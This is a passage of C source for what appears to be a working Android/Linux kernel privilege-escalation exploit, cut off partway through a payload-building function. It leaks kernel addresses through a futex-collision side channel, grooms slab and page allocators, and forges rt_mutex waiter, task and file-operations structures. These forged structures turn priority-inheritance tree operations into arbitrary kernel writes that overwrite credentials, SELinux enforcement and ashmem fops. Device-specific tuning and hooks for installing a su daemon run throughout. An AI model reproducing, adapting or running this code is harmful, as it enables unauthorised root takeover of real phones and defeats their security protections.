#include "common.h"
#include "runtime_struct_offsets.h"
#include "kernelsnitch/kernelsnitch.h"

static struct kernelsnitch_shared_state *ks;
static size_t mm_objs_per_slab;
static unsigned char *skb_buf;
static int reclaim_sv[RECLAIM_SOCKETS_MAX][2] = {
    [0 ... RECLAIM_SOCKETS_MAX - 1] = {-1, -1}};
static struct mm_ctx prepare_ctx;
static struct mm_ctx spray_ctx;
static struct mm_ctx pre_ctx;
static struct mm_ctx post_ctx;
static struct mm_ctx tail_ctx;
static pid_t child_leak;

uintptr_t page_base;
uintptr_t last_mm_struct;
uintptr_t fake_lock;
uintptr_t fake_w0;
uintptr_t fake_task;
uintptr_t fake_parent;
uintptr_t fake_right;
uintptr_t fake_left;
uintptr_t fake_fops;
uintptr_t binwrite_target;
char ashmem_path[256] = "/dev/ashmem";

/* 2-write support */
int pselect_custom_write;
volatile int pselect_last_route_signal;
uintptr_t pselect_custom_target;
uintptr_t pselect_custom_value;
int pselect_child_node;  /* 1=write page+0x100 (preserves initialized), 0=write zero */

void set_pselect_write_mode(uintptr_t target, uintptr_t value, int mode) {
  pselect_custom_target = target;
  pselect_custom_value = value;
  pselect_custom_write = mode;
}

void clear_pselect_write(void) {
  pselect_custom_write = 0;
  pselect_custom_target = 0;
  pselect_custom_value = 0;
}

/* Per-device exploit tuning: zero fields in the active device entry fall
 * back to the upstream defaults from common.h. */
uint32_t cfg_mm_struct_sz(void) {
  return (active_offsets && active_offsets->mm_struct_sz)
             ? active_offsets->mm_struct_sz : MM_STRUCT_SZ;
}
uint32_t cfg_ksnitch_collisions(void) {
  return (active_offsets && active_offsets->ksnitch_collisions)
             ? active_offsets->ksnitch_collisions : KSNITCH_COLLISIONS;
}
uint32_t cfg_skb_reclaim_sends(void) {
  return (active_offsets && active_offsets->skb_reclaim_sends)
             ? active_offsets->skb_reclaim_sends : SKB_RECLAIM_SENDS;
}
uint32_t cfg_skb_warmup_segs(void) {
  return (active_offsets && active_offsets->skb_warmup_segs)
             ? active_offsets->skb_warmup_segs : SKB_WARMUP_SEGS_DEFAULT;
}
uint32_t cfg_reclaim_sockets(void) {
  uint32_t n = (active_offsets && active_offsets->reclaim_sockets)
                   ? active_offsets->reclaim_sockets : RECLAIM_SOCKETS_DEFAULT;
  if (n > RECLAIM_SOCKETS_MAX) n = RECLAIM_SOCKETS_MAX;
  if (n < 1) n = 1;
  return n;
}
uint32_t cfg_reclaim_sndbuf(void) {
  return (active_offsets && active_offsets->reclaim_sndbuf)
             ? active_offsets->reclaim_sndbuf : RECLAIM_SNDBUF_DEFAULT;
}
uint32_t cfg_tail_pages(void) {
  return (active_offsets && active_offsets->tail_pages)
             ? active_offsets->tail_pages : TAIL_PAGES_DEFAULT;
}

void setup_kernelsnitch(void) {
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  ks = kernelsnitch_setup(
      cfg_mm_struct_sz(), MM_ORDER, cpu_count, cfg_ksnitch_collisions(),
      getenv("KS_VERBOSE") ? 1 : 0,
      /* mte_enabled=0: verified on yunluo — the collision equations have a
       * unique solution at an untagged address (0xffffff80a74fda00) on the
       * 0x40 grid, so current->mm in the futex key carries no MTE tag. */
      0);
}

int kernelsnitch_collisions_ready(void) {
  return kernelsnitch_found_collisions(ks);
}

void run_kernelsnitch_bruteforce(void) {
  kernelsnitch_bruteforce(ks);
}

uintptr_t current_kernelsnitch_mm_struct(void) {
  return ks->mm_struct;
}

uintptr_t cleanup_kernelsnitch(void) {
  uintptr_t leaked = kernelsnitch_cleanup(ks);
  ks = NULL;
  return leaked;
}

__attribute__((weak))
int install_embedded_su(pid_t *daemon_pid) {
  if (daemon_pid) {
    *daemon_pid = -1;
  }
  errno = ENOSYS;
  return 0;
}

__attribute__((weak))
int install_embedded_wallpaper(void) {
  errno = ENOSYS;
  return 0;
}

void read_first_line(const char *path, char *buf, size_t len) {
  if (!len) {
    return;
  }
  snprintf(buf, len, "unreadable");
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  ssize_t n = read(fd, buf, len - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    errno = saved_errno;
    snprintf(buf, len, "unreadable");
    return;
  }
  buf[n] = 0;
  buf[strcspn(buf, "\r\n")] = 0;
}

void log_startup_context(void) {
  char attr[256];
  char enforce[32];
  char status[4096];
  char limits[160] = "NoNewPrivs=? Seccomp=? Seccomp_filters=?";
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  int fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, status, sizeof(status) - 1);
    close(fd);
    if (n > 0) {
      status[n] = 0;
      const char *names[] = {"NoNewPrivs:", "Seccomp:", "Seccomp_filters:"};
      char values[3][32] = {"?", "?", "?"};
      for (size_t i = 0; i < 3; i++) {
        char *p = strstr(status, names[i]);
        if (p) {
          p += strlen(names[i]);
          while (*p == '\t' || *p == ' ') {
            p++;
          }
          size_t len = strcspn(p, "\r\n");
          if (len >= sizeof(values[i])) {
            len = sizeof(values[i]) - 1;
          }
          memcpy(values[i], p, len);
          values[i][len] = 0;
        }
      }
      snprintf(limits, sizeof(limits), "NoNewPrivs=%s Seccomp=%s "
               "Seccomp_filters=%s", values[0], values[1], values[2]);
    }
  }
  pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u attr=%s enforce=%s\n",
             getpid(), getuid(), geteuid(), getgid(), getegid(), attr,
             enforce);
  pr_success("startup limits pid=%d %s\n", getpid(), limits);
  pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
             getpid(), BUILD_VARIANT_LABEL);
  pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
             "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
             "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
             getpid(), (unsigned long long)p0_phys_offset,
             (unsigned long long)p0_kernel_phys_load,
             (unsigned long long)(p0_kernel_phys_load - p0_phys_offset),
             (unsigned long long)SLIDE_NFULNL_LOGGER,
             (unsigned long long)SLIDE_RANDOM_BOOT_ID_DATA,
             (unsigned long long)SLIDE_INIT_TASK,
             (unsigned long long)SLIDE_ROOT_TASK_GROUP,
             (unsigned long long)SLIDE_SYSCTL_BOOTID);
}

void log_slide_child_context(void) {
  char attr[256];
  char enforce[32];
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  pr_success("slide child context route=%s pid=%d uid=%u euid=%u gid=%u "
             "egid=%u attr=%s enforce=%s\n",
             "pselect", getpid(), getuid(), geteuid(), getgid(), getegid(),
             attr, enforce);
}

void disable_rseq_for_thread(void) {
  return;
}

long futex_op(uint32_t *uaddr, int op, uint32_t val,
              const struct timespec *timeout, uint32_t *uaddr2,
              uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

long sched_setattr_tid(int tid, int nice_value) {
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = 3;    /* SCHED_BATCH — nice change triggers PI walk (pi=true) */
  attr.sched_nice = nice_value;
  errno = 0;
  long ret = syscall(274, tid, &attr, 0);
  if (ret != 0) {
    pr_error("sched_setattr(%d,BATCH,nice=%d) ret=%ld errno=%d\n", tid, nice_value, ret, errno);
  }
  return ret;
}

int try_cache_ashmem_path(const char *path) {
  int fd = open(path, O_RDWR | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }

  close(fd);
  snprintf(ashmem_path, sizeof(ashmem_path), "%s", path);
  return 1;
}

int same_rdev_path(const char *path, dev_t rdev) {
  struct stat st;
  if (stat(path, &st) != 0) {
    return 0;
  }
  return S_ISCHR(st.st_mode) && st.st_rdev == rdev;
}

void init_ashmem_path(void) {
  char boot_id[128];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, boot_id, sizeof(boot_id) - 1);
    close(fd);
    if (n > 0) {
      boot_id[n] = 0;
      boot_id[strcspn(boot_id, "\r\n")] = 0;

      char path[256];
      snprintf(path, sizeof(path), "/dev/ashmem%s", boot_id);
      if (try_cache_ashmem_path(path)) {
        return;
      }
    }
  }

  struct stat base;
  int have_base = stat("/dev/ashmem", &base) == 0;
  have_base = have_base && S_ISCHR(base.st_mode);
  DIR *dir = opendir("/dev");
  if (dir && have_base) {
    struct dirent *de;
    while ((de = readdir(dir)) != NULL) {
      if (strncmp(de->d_name, "ashmem", 6) != 0 ||
          strcmp(de->d_name, "ashmem") == 0) {
        continue;
      }

      char path[256];
      snprintf(path, sizeof(path), "/dev/%s", de->d_name);
      if (same_rdev_path(path, base.st_rdev) &&
          try_cache_ashmem_path(path)) {
        closedir(dir);
        return;
      }
    }
  }
  if (dir) {
    closedir(dir);
  }
}

int open_ashmem_device(void) {
  return SYSCHK(open(ashmem_path, O_RDWR | O_CLOEXEC));
}

int has_zero_byte(uintptr_t value) {
  for (int i = 0; i < 8; i++) {
    if (((value >> (i * 8)) & 0xff) == 0) {
      return 1;
    }
  }
  return 0;
}

/* Physical load address of the kernel image. Chosen by the bootloader, so it
 * varies per SoC/board and is NOT derivable from the kernel image or DT.
 * Verified on OnePlus 15 (SM8850/canoe) via /proc/iomem "Kernel code" =
 * 0xc7810000 (= _stext; _text is 0x10000 lower) -> 0xc7800000, stable across
 * boots. Override at runtime with KPHYS=0x... when porting to a new board. */
uint64_t p0_kernel_phys_load = P0_KERNEL_PHYS_LOAD;
uint64_t p0_phys_offset = P0_PHYS_OFFSET;
uint64_t p0_kimage_text_base = _KIMAGE_TEXT_BASE_DEFAULT;

uintptr_t g_init_cred_image;

void init_p0_profile(void) {
  if (!g_init_cred_image) g_init_cred_image = INIT_CRED;
  char *v = getenv("KPHYS");
  if (v) {
    p0_kernel_phys_load = strtoull(v, NULL, 0);
  }
  pr_info("p0 kernel_phys_load=%016llx phys_offset=%016llx delta=%016llx\n",
          (unsigned long long)p0_kernel_phys_load,
          (unsigned long long)p0_phys_offset,
          (unsigned long long)(p0_kernel_phys_load - p0_phys_offset));
}

uintptr_t p0_data_alias(uintptr_t image_addr) {
  uintptr_t off = image_addr - KIMAGE_TEXT_BASE;
  uintptr_t phys = p0_kernel_phys_load + off;
  return ((phys - p0_phys_offset) | P0_PAGE_OFFSET);
}

uintptr_t p0_alias_image_offset(uintptr_t data_alias) {
  return (data_alias - P0_PAGE_OFFSET) - (p0_kernel_phys_load - p0_phys_offset);
}

uintptr_t data_addr(uintptr_t image_addr) {
  return p0_data_alias(image_addr);
}

uintptr_t kaslr_image_addr(uintptr_t image_addr) {
  if (!kaslr_done) {
    return image_addr;
  }
  return kaslr_base + (image_addr - KIMAGE_TEXT_BASE);
}

uintptr_t text_addr(uintptr_t image_addr) {
  return kaslr_image_addr(image_addr);
}

uintptr_t slide_canon_addr(uintptr_t data_alias) {
  return kaslr_base + p0_alias_image_offset(data_alias);
}

uintptr_t canon_addr(uintptr_t image_addr) {
  return text_addr(image_addr);
}

void put64(unsigned char *p, size_t off, uint64_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put32(unsigned char *p, size_t off, uint32_t value) {
  memcpy(p + off, &value, sizeof(value));
}

static void fill_init_cred_copy(unsigned char *p, size_t off) {
  unsigned char *c = p + off;
  memset(c, 0, 136);
  put32(c, 0, 1);
  put64(c, 48, 0xFFFFFFFFFFFFFFFFULL);
  put64(c, 56, 0xFFFFFFFFFFFFFFFFULL);
  put64(c, 64, 0xFFFFFFFFFFFFFFFFULL);
  put64(c, 72, 0xFFFFFFFFFFFFFFFFULL);
  put64(c, 80, 0xFFFFFFFFFFFFFFFFULL);
}

void put_fake_fops_table(unsigned char *p, size_t off) {
  int k510 = active_offsets && active_offsets->uname_r &&
             strncmp(active_offsets->uname_r, "5.10.", 5) == 0;
  put64(p, off + FOPS_OWNER_OFF, 0);
  put64(p, off + FOPS_LLSEEK_OFF,
        fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
  if (k510) {
    /* 5.10 configfs bin file ops use .read/.write, not read_iter/write_iter */
    put64(p, off + FOPS_READ_OFF, text_addr(CONFIGFS_READ_ITER));
    put64(p, off + FOPS_WRITE_OFF, text_addr(CONFIGFS_BIN_WRITE_ITER));
    put64(p, off + FOPS_READ_ITER_OFF, 0);
    put64(p, off + FOPS_WRITE_ITER_OFF, 0);
  } else {
    put64(p, off + FOPS_READ_OFF, 0);
    put64(p, off + FOPS_WRITE_OFF, 0);
    put64(p, off + FOPS_READ_ITER_OFF, text_addr(CONFIGFS_READ_ITER));
    put64(p, off + FOPS_WRITE_ITER_OFF, text_addr(CONFIGFS_BIN_WRITE_ITER));
  }
  put64(p, off + FOPS_IOCTL_OFF, text_addr(ASHMEM_IOCTL));
  put64(p, off + FOPS_COMPAT_IOCTL_OFF, text_addr(ASHMEM_COMPAT_IOCTL));
  put64(p, off + FOPS_MMAP_OFF, text_addr(ASHMEM_MMAP));
  put64(p, off + FOPS_OPEN_OFF, text_addr(ASHMEM_OPEN));
  put64(p, off + FOPS_RELEASE_OFF, text_addr(ASHMEM_RELEASE));
  put64(p, off + FOPS_SPLICE_READ_OFF, text_addr(COPY_SPLICE_READ));
  put64(p, off + FOPS_SHOW_FDINFO_OFF, text_addr(ASHMEM_SHOW_FDINFO));
}

int try_put_blob_no_zeros(int fd, const unsigned char *blob, size_t len) {
  char name[ASHMEM_NAME_LEN];
  memset(name, 0x41, sizeof(name));

  for (size_t i = 0; i < len; i++) {
    name[i] = blob[i] ? blob[i] : 1;
  }
  name[len] = 0;
  return ioctl(fd, ASHMEM_SET_NAME, name);
}

int try_put_blob_zero_at(int fd, const unsigned char *blob, size_t pos) {
  char name[ASHMEM_NAME_LEN];
  memset(name, 0x41, sizeof(name));

  for (size_t i = 0; i < pos; i++) {
    name[i] = blob[i] ? blob[i] : 1;
  }
  name[pos] = 0;
  return ioctl(fd, ASHMEM_SET_NAME, name);
}

int try_set_ashmem_name_blob(int fd, const unsigned char *blob, size_t len) {
  if (try_put_blob_no_zeros(fd, blob, len) != 0) {
    return -1;
  }

  for (size_t i = len; i > 0; i--) {
    if (blob[i - 1] == 0 &&
        try_put_blob_zero_at(fd, blob, i - 1) != 0) {
      return -1;
    }
  }
  return 0;
}

pid_t clone_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(0);
    }
    pin_to_core(CORE);
    for (;;) {
      pause();
    }
  }
  return child;
}

pid_t clone_leak_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    kernelsnitch_find_collisions(ks);
    exit(0);
  }
  return child;
}

int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return SYSCHK(open(path, O_RDONLY));
}

void kill_child(pid_t child) {
  if (child <= 0) {
    return;
  }
  SYSCHK(kill(child, SIGKILL));
  SYSCHK(waitpid(child, NULL, 0));
}

void close_reclaim_sockets(void) {
  for (int s = 0; s < RECLAIM_SOCKETS_MAX; s++) {
    for (int i = 0; i < 2; i++) {
      if (reclaim_sv[s][i] >= 0) {
        close(reclaim_sv[s][i]);
        reclaim_sv[s][i] = -1;
      }
    }
  }
}

void close_ctx_memfds(struct mm_ctx *ctx) {
  for (size_t i = 0; i < ctx->mm_cnt; i++) {
    if (ctx->memfds[i] > 0) {
      close(ctx->memfds[i]);
      ctx->memfds[i] = -1;
    }
  }
}

void free_ctx_storage(struct mm_ctx *ctx) {
  free(ctx->childs);
  free(ctx->memfds);
  ctx->childs = NULL;
  ctx->memfds = NULL;
  ctx->mm_cnt = 0;
}

void cleanup_page_prepare_state(void) {
  close_ctx_memfds(&prepare_ctx);
  close_ctx_memfds(&spray_ctx);
  close_ctx_memfds(&pre_ctx);
  close_ctx_memfds(&post_ctx);
  close_ctx_memfds(&tail_ctx);
  if (memfd_leak > 0) {
    close(memfd_leak);
    memfd_leak = -1;
  }
  free_ctx_storage(&prepare_ctx);
  free_ctx_storage(&spray_ctx);
  free_ctx_storage(&pre_ctx);
  free_ctx_storage(&post_ctx);
  free_ctx_storage(&tail_ctx);
  free(skb_buf);
  skb_buf = NULL;
}

static void slab_snapshot_line(const char *buf, const char *name, char *out,
                               size_t outsz) {
  char key[64];
  snprintf(key, sizeof(key), "\n%s ", name);
  const char *p = strstr(buf, key);
  if (!p) {
    snprintf(out, outsz, "%s=n/a", name);
    return;
  }
  p++;
  const char *e = strchr(p, '\n');
  size_t l = e ? (size_t)(e - p) : strlen(p);
  char line[256];
  if (l >= sizeof(line)) l = sizeof(line) - 1;
  memcpy(line, p, l);
  line[l] = 0;
  unsigned long act = 0, num = 0, sa = 0, sb = 0, sc = 0;
  char *sd = strstr(line, "slabdata");
  if (sd) sscanf(sd, "slabdata %lu %lu %lu", &sa, &sb, &sc);
  sscanf(line, "%*s %lu %lu", &act, &num);
  snprintf(out, outsz, "%s:%lu/%lu sl=%lu/%lu", name, act, num, sa, sb);
}

/* Diagnostic: sample /proc/slabinfo (world-readable on this device) around the
 * base-slab release so we can see whether close(memfd_leak) actually returns
 * the empty mm_struct slab page to the buddy allocator (mm_struct num_objs
 * drops by 34 / slab count drops by 1) and which kmalloc cache steals it. */
static void log_slab_snapshot(const char *tag) {
  int fd = open("/proc/slabinfo", O_RDONLY);
  if (fd < 0) {
    pr_info("slab[%s] open errno=%d\n", tag, errno);
    return;
  }
  static char buf[262144];
  /* /proc/slabinfo is generated by seq_file: each read() returns at most one
   * page, so a single read only yields the first ~4KB (entries A..F) and
   * never reaches mm_struct. Loop until EOF. */
  size_t off = 0;
  while (off < sizeof(buf) - 1) {
    ssize_t r = read(fd, buf + off, sizeof(buf) - 1 - off);
    if (r < 0) {
      if (errno == EINTR) continue;
      break;
    }
    if (r == 0) break;
    off += (size_t)r;
  }
  close(fd);
  if (off == 0) {
    pr_info("slab[%s] read errno=%d\n", tag, errno);
    return;
  }
  buf[off] = 0;
  char a[64], b[64], c[64], d[64], e[64];
  slab_snapshot_line(buf, "mm_struct", a, sizeof(a));
  slab_snapshot_line(buf, "kmalloc-4k", b, sizeof(b));
  slab_snapshot_line(buf, "kmalloc-8k", c, sizeof(c));
  slab_snapshot_line(buf, "kmalloc-2k", d, sizeof(d));
  slab_snapshot_line(buf, "skbuff_head_cache", e, sizeof(e));
  pr_info("slab[%s] %s %s %s %s %s\n", tag, a, b, c, d, e);
}

/* MOVABLE-path reclaim. If the freed base slab page sits on a
 * MIGRATE_MOVABLE pageblock free list (pageblock type stays MOVABLE when a
 * small-order fallback steal is not allowed to change it), the UNMOVABLE
 * order-3 skb frag allocations can never pick it. Anonymous page faults use
 * GFP_HIGHUSER_MOVABLE order-0 allocations: rmqueue_bulk/__rmqueue_smallest
 * walks order 0..2 first and then splits an order-3 MOVABLE block (the low
 * 4KB half, i.e. base itself, is returned to the faulting page; the other 7
 * pages feed the lower lists). Filling every faulted 4KB page with the 4KB
 * payload window skb_buf[LOCK_OFF..LOCK_OFF+4096) makes whichever page lands
 * on the base page carry fake_lock@0, fops@0x100, fake_w0@0x300,
 * fake_task@0x400. THP is disabled on this device ([never]), so faults are
 * order-0. */
static unsigned char *flood_ptr;
static size_t flood_size;

static void release_flood(void) {
  if (flood_ptr) {
    munmap(flood_ptr, flood_size);
    flood_ptr = NULL;
    flood_size = 0;
  }
}

/* Drop the previous attempt's anonymous flood mapping. Must be called before
 * any large fork burst (slab_drain): forking a process that still holds the
 * 512MB flood mapping copies its ~1MB of page tables for every child, which
 * makes 2000 slab_drain forks take minutes. */
void release_flood_pages(void) { release_flood(); }

static void flood_movable_payload(const unsigned char *buf) {
  const char *fs = getenv("FLOOD_MB");
  long mb = fs ? atol(fs) : 512;
  if (mb <= 0) {
    return;
  }
  size_t bytes = (size_t)mb << 20;
  unsigned char *mem = mmap(NULL, bytes, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (mem == MAP_FAILED) {
    pr_info("flood: mmap %ld MB failed errno=%d\n", mb, errno);
    return;
  }
  unsigned char tpl[4096];
  memcpy(tpl, buf + LOCK_OFF, sizeof(tpl));
  for (size_t off = 0; off < bytes; off += 4096) {
    memcpy(mem + off, tpl, sizeof(tpl));
  }
  flood_ptr = mem;
  flood_size = bytes;
  pr_info("flood: mapped and filled %ld MB at %p\n", mb, mem);
}

int clone_memfd(void) {
  pid_t child = clone_child();
  int fd = open_memfd(child);
  kill_child(child);
  return fd;
}

void prepare_ctxs(void) {
  int prepare_slabs = env_int_range("PREPARE_SLABS", 32, 4, 64);
  prepare_ctx.mm_cnt = prepare_slabs * mm_objs_per_slab;
  prepare_ctx.childs = calloc(sizeof(pid_t), prepare_ctx.mm_cnt);
  prepare_ctx.memfds = calloc(sizeof(int), prepare_ctx.mm_cnt);

  spray_ctx.mm_cnt = (1 + MM_PARTIALS) * mm_objs_per_slab;
  spray_ctx.childs = calloc(sizeof(pid_t), spray_ctx.mm_cnt);
  spray_ctx.memfds = calloc(sizeof(int), spray_ctx.mm_cnt);

  pre_ctx.mm_cnt = mm_objs_per_slab - 1;
  pre_ctx.childs = calloc(sizeof(pid_t), pre_ctx.mm_cnt);
  pre_ctx.memfds = calloc(sizeof(int), pre_ctx.mm_cnt);

  post_ctx.mm_cnt = mm_objs_per_slab;
  post_ctx.childs = calloc(sizeof(pid_t), post_ctx.mm_cnt);
  post_ctx.memfds = calloc(sizeof(int), post_ctx.mm_cnt);

  tail_ctx.mm_cnt = cfg_tail_pages() * mm_objs_per_slab;
  tail_ctx.childs = calloc(sizeof(pid_t), tail_ctx.mm_cnt);
  tail_ctx.memfds = calloc(sizeof(int), tail_ctx.mm_cnt);
}

int prepare_skb_payload(uintptr_t base, int payload_mode) {
  memset(skb_buf, 0, SKB_SEND_SIZE);

  uintptr_t payload_base = base + SKB_DATA_DELTA;

  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  fake_fops = payload_base + FOPS_TABLE_OFF;
  if (payload_mode == PAGE_PAYLOAD_FOPS) {
    if (pselect_custom_write) {
      if (pselect_child_node) {
        if (pselect_custom_write == 4) {
          /* Write 4 (fops redirect): the actual write goes through W0's
           * pi_tree (not the main tree). Set main tree to harmless values.
           * The real write: rb_set_parent(pi_right=MISC_FOPS, parent=fake_fops)
           * → writes fake_fops|color to *(MISC_FOPS). See pi_waiters setup below. */
          fake_right = 0;
        } else if (pselect_custom_write == 3) {
          fake_right = pselect_custom_value;
        } else if (pselect_custom_write == 2) {
          /* Write 2 (cred): child = REAL init_cred via the KIMAGE alias
           * (text_addr), NOT the direct-map alias: the direct map of kernel
           * .data can be read-only and fault on the rb_erase side-write
           * (motogstylus2023 BUGS-FIXED Bug #1). */
          fake_right = text_addr(g_init_cred_image);
        } else {
          /* Write 1 (selinux): child = base+0x100 → byte0=0, byte1=1 */
          fake_right = base + 0x100;
        }
      } else {
        fake_right = 0;  /* leaf: write 0 */
      }
      fake_left = 0;
      if (pselect_custom_write == 2) {
        fake_fops = payload_base + CRED_COPY_OFF;
      }
      fake_parent = pselect_custom_target - 8;
      if (!pselect_custom_value) {
        pselect_custom_value = fake_fops;
      }
    } else {
      fake_parent = fake_fops;
      fake_right = data_addr(ASHMEM_MISC_FOPS);
      fake_left = 0;
    }
    binwrite_target = payload_base + SCRATCH_OFF;
  } else {
    fake_parent = data_addr(ASHMEM_MISC_FOPS) - 8;
    fake_right = fake_fops;
    fake_left = payload_base + LEFT_OFF;
    binwrite_target = payload_base + FOPS_OFF + 0x700;
  }

  uintptr_t write_pc = fake_parent;
  uintptr_t write_right = fake_right;
  uintptr_t write_left = fake_left;
  uint64_t waiter_task = text_addr(INIT_TASK);
  uint64_t task_group = text_addr(ROOT_TASK_GROUP);
  /* [11] rt_mutex_adjust_prio(fake_task) calls rt_mutex_setprio(fake_task,
   * pi_task) where pi_task = top-pi-waiter(fake_task)->task. After
   * rt_mutex_enqueue_pi(fake_task, stack_waiter) the top pi waiter is the
   * stack waiter whose ->task is waiter word6 = select out[1] = fake_task
   * (custom write modes). rt_mutex_setprio bails out early only if
   * p->pi_top_task == pi_task && prio == p->prio (prio=min(120, 120)=120
   * since fake_task->prio/normal_prio are both 120). Otherwise it calls
   * __task_rq_lock(fake_task) which retakes the already held pi_lock and
   * deadlocks/crashes. So pi_top_task must equal fake_task here. */
  uint64_t pi_top_task =
      (payload_mode == PAGE_PAYLOAD_FOPS && pselect_custom_write)
          ? (uint64_t)fake_task
          : text_addr(INIT_TASK);
  if (pselect_custom_write == 4) {
    /* Mode 4 fops redirect: W0's pi_tree drives the write.
     * pi_parent = fake_fops (parent for rb_set_parent)
     * pi_right = ASHMEM_MISC_FOPS (child that gets rb_set_parent called on it)
     * rb_set_parent(child=MISC_FOPS, parent=fake_fops) writes fake_fops|color to *MISC_FOPS */
    write_pc = fake_fops;
    write_right = data_addr(ASHMEM_MISC_FOPS);
    write_left = 0;
  }
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    write_pc = SLIDE_LOGGERS_0_1;
    write_right = 0;
    write_left = SLIDE_RANDOM_BOOT_ID_DATA;
    waiter_task = SLIDE_INIT_TASK;
    task_group = SLIDE_ROOT_TASK_GROUP;
    pi_top_task = SLIDE_INIT_TASK;
  }

  int compact = active_offsets && active_offsets->waiter_compact;
  uint64_t waiter_pi_tree_off =
      compact ? 0x18ULL : (uint64_t)FAKE_WAITER_PI_TREE_ENTRY_OFF;
  for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += ORDER3_SIZE) {
    unsigned char *p = skb_buf + chunk + SKB_FRAG_BIAS;

    put32(p, LOCK_OFF + 0x00, 0);
    if (payload_mode == PAGE_PAYLOAD_SLIDE) {
      put64(p, LOCK_OFF + 0x08, fake_w0);
      put64(p, LOCK_OFF + 0x10, fake_w0);
      put64(p, LOCK_OFF + 0x18, fake_task | 1);
    } else {
      put64(p, LOCK_OFF + 0x08, fake_w0);
      put64(p, LOCK_OFF + 0x10, fake_w0);
      put64(p, LOCK_OFF + 0x18, fake_task | 1);
    }

    put64(p, W0_OFF + 0x00, 1);
    put64(p, W0_OFF + 0x08, 0);
    put64(p, W0_OFF + 0x10, 0);
    if (compact) {
      /* 5.10 compact waiter layout: tree_entry @0x00, pi_tree_entry @0x18,
       * task @0x30, lock @0x38, prio @0x40, deadline @0x48. */
      put64(p, W0_OFF + 0x18, write_pc);
      put64(p, W0_OFF + 0x20, write_right);
      put64(p, W0_OFF + 0x28, write_left);
      put64(p, W0_OFF + 0x30, waiter_task);
      put64(p, W0_OFF + 0x38, fake_lock);
      put32(p, W0_OFF + 0x40, FAKE_WAITER_PRIO);
      put64(p, W0_OFF + 0x48, 0);
    } else {
      /* 6.12 nested waiter: tree_prio/deadline between tree and pi_tree */
      put32(p, W0_OFF + FAKE_WAITER_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
      put64(p, W0_OFF + FAKE_WAITER_TREE_DEADLINE_OFF, 0);
      put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
      put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
      put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
      put32(p, W0_OFF + FAKE_WAITER_PI_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
      put64(p, W0_OFF + FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
      put64(p, W0_OFF + FAKE_WAITER_TASK_OFF, waiter_task);
      put64(p, W0_OFF + FAKE_WAITER_LOCK_OFF, fake_lock);
      put32(p, W0_OFF + FAKE_WAITER_WAKE_STATE_OFF, 0);
      put64(p, W0_OFF + FAKE_WAITER_WW_CTX_OFF, 0);
    }

    put32(p, FAKE_TASK_OFF + FAKE_TASK_USAGE_OFF, 0x100);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_NORMAL_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PI_LOCK_OFF, 0);
    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      if (pselect_custom_write) {
        /* 5.10.198 chainwalk [11] does rt_mutex_dequeue_pi(fake_task, W0):
         * rb_erase_cached(&W0->pi_tree, &fake_task->pi_waiters) is the ghost
         * write (W0's pi_tree pc = target-8, rb_right = base+0x100), followed
         * by rt_mutex_enqueue_pi(fake_task, stack waiter). rb_erase_cached
         * does not clear root->rb_node (parent is target-8, not NULL), so if
         * fake_task->pi_waiters initially pointed at W0, the enqueue would
         * walk a stale self-referential RB_CLEAR_NODE node and rb_insert_color
         * would spin with gparent == parent. Keeping the tree empty makes the
         * dequeue still erase (it only uses W0's fields) and the enqueue a
         * clean single-node insert (parent NULL -> BLACK, stops at once). */
        put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF, 0);
        put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08, 0);
      } else {
        put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF, 0);
        put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08, 0);
      }
    } else {
